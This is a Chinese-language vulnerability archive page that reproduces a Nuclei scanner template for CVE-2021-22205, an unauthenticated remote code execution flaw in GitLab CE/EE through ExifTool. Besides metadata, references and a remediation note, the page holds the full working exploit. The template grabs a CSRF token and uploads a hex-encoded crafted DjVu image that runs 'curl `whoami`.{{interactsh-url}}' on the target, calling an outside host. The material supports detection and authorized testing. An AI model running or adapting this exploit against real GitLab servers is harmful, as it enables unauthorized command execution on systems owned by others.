---
title: 'gitlab-rce: GitLab CE/EE Unauthenticated RCE Using ExifTool'
cve: ''
severity: 高危
type: ''
vendor: gitlab
product: GitLab CE EE
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gitlab/gitlab-rce.yaml
biupoc_url: https://poc.biu.life/ti/vusmJk_JGGK4a0bY5RZwMxkejtENlzSWq6Q0P5gdTqNUZY5Vn1gvQdA1kOmIYwNR21VvlFI-OCNn-1ROzrOau_RPhAklNGpw1vtZ4JDiNQFtpg
references:
- https://github.com/inspiringz/CVE-2021-22205
- https://www.rapid7.com/blog/post/2021/11/01/gitlab-unauthenticated-remote-code-execution-cve-2021-22205-exploited-in-the-wild/
- https://nvd.nist.gov/vuln/detail/CVE-2021-22205
- https://www.exploit-db.com/exploits/50532
- https://gitlab.com/gitlab-org/gitlab/-/issues/327121
- https://hackerone.com/reports/1154542
- https://github.com/CsEnox/Gitlab-Exiftool-RCE
- https://www.sentinelone.com/vulnerability-database/cve-2021-22205/
- https://pentest-tools.com/blog/detect-and-exploit-gitlab-ce-ee-rce-with-pentest-tools-com-cve-2021-22205
- https://www.rapid7.com/db/modules/exploit/multi/http/gitlab_exif_rce/
---

# gitlab-rce: GitLab CE/EE Unauthenticated RCE Using ExifTool

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vusmJk_JGGK4a0bY5RZwMxkejtENlzSWq6Q0P5gdTqNUZY5Vn1gvQdA1kOmIYwNR21VvlFI-OCNn-1ROzrOau_RPhAklNGpw1vtZ4JDiNQFtpg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GitLab CE EE
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GitLab CE/EE contains a vulnreability which allows a specially crafted image passed to a file parser to perform a command execution attack. Versions impacted are between 11.9-13.8.7, 13.9-13.9.5, and 13.10-13.10.2.

## PoC

```yaml
id: gitlab-rce

info:
  name: GitLab CE/EE Unauthenticated RCE Using ExifTool
  author: pdteam
  severity: critical
  description: GitLab CE/EE contains a vulnreability which allows a specially crafted image passed to a file parser to perform a command execution attack. Versions impacted are between 11.9-13.8.7, 13.9-13.9.5, and 13.10-13.10.2.
  remediation: Upgrade to versions 13.10.3, 13.9.6, 13.8.8, or higher.
  reference:
    - https://security.humanativaspa.it/gitlab-ce-cve-2021-22205-in-the-wild/
    - https://hackerone.com/reports/1154542
    - https://nvd.nist.gov/vuln/detail/CVE-2021-22205
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-22205
    cwe-id: CWE-77,CWE-78
    cpe: cpe:2.3:a:gitlab:gitlab:*:*:*:*:enterprise:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.title:"GitLab"
    product: gitlab
    vendor: gitlab
  tags: oast,intrusive,hackerone,cve,cve2021,gitlab,rce,kev,vuln

http:
  - raw:
      - |
        GET /users/sign_in HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
      - |
        POST /uploads/user HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryIMv3mxRg59TkFSX5
        X-CSRF-Token: {{csrf-token}}

        {{hex_decode('0D0A2D2D2D2D2D2D5765624B6974466F726D426F756E64617279494D76336D7852673539546B465358350D0A436F6E74656E742D446973706F736974696F6E3A20666F726D2D646174613B206E616D653D2266696C65223B2066696C656E616D653D22746573742E6A7067220D0A436F6E74656E742D547970653A20696D6167652F6A7065670D0A0D0A41542654464F524D000003AF444A564D4449524D0000002E81000200000046000000ACFFFFDEBF992021C8914EEB0C071FD2DA88E86BE6440F2C7102EE49D36E95BDA2C3223F464F524D0000005E444A5655494E464F0000000A00080008180064001600494E434C0000000F7368617265645F616E6E6F2E696666004247343400000011004A0102000800088AE6E1B137D97F2A89004247343400000004010FF99F4247343400000002020A464F524D00000307444A5649414E546100000150286D657461646174610A0928436F7079726967687420225C0A22202E2071787B')}}curl `whoami`.{{interactsh-url}}{{hex_decode('7D202E205C0A2220622022292029202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020202020200A0D0A2D2D2D2D2D2D5765624B6974466F726D426F756E64617279494D76336D7852673539546B465358352D2D0D0A')}}

    max-redirects: 3

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'Failed to process image'

      - type: status
        status:
          - 422

    extractors:
      - type: regex
        name: csrf-token
        internal: true
        group: 1
        regex:
          - 'csrf-token" content="(.*?)" />'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z]+)'
# digest: 490a00463044022003ae2c3d4705b4cd56c3b2fd98118ce602cc929dbc232ebcc3ad841f175eb83202203344e94c7532624da051041dee9b72b89ad82bef1452cddf9a721bc832eb258a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitlab-rce-gitlab-ce-ee-unauthenticated-rce-using-exiftool.yaml`](../../pocs/2025/2025_gitlab-rce-gitlab-ce-ee-unauthenticated-rce-using-exiftool.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gitlab/gitlab-rce.yaml
- https://github.com/inspiringz/CVE-2021-22205
- https://www.rapid7.com/blog/post/2021/11/01/gitlab-unauthenticated-remote-code-execution-cve-2021-22205-exploited-in-the-wild/
- https://nvd.nist.gov/vuln/detail/CVE-2021-22205
- https://www.exploit-db.com/exploits/50532
- https://gitlab.com/gitlab-org/gitlab/-/issues/327121
- https://hackerone.com/reports/1154542
- https://github.com/CsEnox/Gitlab-Exiftool-RCE
- https://www.sentinelone.com/vulnerability-database/cve-2021-22205/
- https://pentest-tools.com/blog/detect-and-exploit-gitlab-ce-ee-rce-with-pentest-tools-com-cve-2021-22205
- https://www.rapid7.com/db/modules/exploit/multi/http/gitlab_exif_rce/
